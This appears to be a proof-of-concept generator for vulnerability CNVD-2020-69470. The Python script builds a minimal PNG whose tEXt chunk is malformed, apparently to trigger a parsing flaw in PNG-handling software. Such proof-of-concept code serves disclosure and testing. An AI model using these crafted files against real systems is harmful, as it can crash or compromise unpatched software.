#!/usr/bin/env python3

import argparse
import zlib

from construct import Bytes, Const, GreedyRange, Int32ub, Struct, this

Chunk = Struct(
    "length" / Int32ub,
    "type" / Bytes(4),
    "data" / Bytes(this.length),
    "crc" / Int32ub,
)

PNG = Struct(
    "signature" / Const(b"\x89PNG\r\n\x1a\n"),
    "chunks" / GreedyRange(Chunk),
)


def calc_crc(chunk_type: bytes, chunk_data: bytes) -> int:
    return zlib.crc32(chunk_type + chunk_data) & 0xFFFFFFFF


def create_chunk(chunk_type: bytes, chunk_data: bytes) -> dict:
    return {
        "length": len(chunk_data),
        "type": chunk_type,
        "data": chunk_data,
        "crc": calc_crc(chunk_type, chunk_data),
    }


def create_poc_png(output_file: str) -> None:
    ihdr_data = b"\x00\x00\x00\x01\x00\x00\x00\x01\x08\x00\x00\x00\x00"
    idat_data = zlib.compress(b"\x00\x00")

    chunks = [
        create_chunk(b"IHDR", ihdr_data),
        create_chunk(b"IDAT", idat_data),
        create_chunk(b"tEXt", b"AAAA"),
        create_chunk(b"IEND", b""),
    ]

    PNG.build_file(dict(chunks=chunks), output_file)
    print(f"Created POC file: {output_file}")


def main():
    parser = argparse.ArgumentParser(description="Generate POC PNG for CNVD-2020-69470")
    parser.add_argument(
        "-o",
        "--output",
        default="poc.png",
        help="Output PNG file path (default: poc.png)",
    )
    args = parser.parse_args()

    create_poc_png(args.output)


if __name__ == "__main__":
    main()
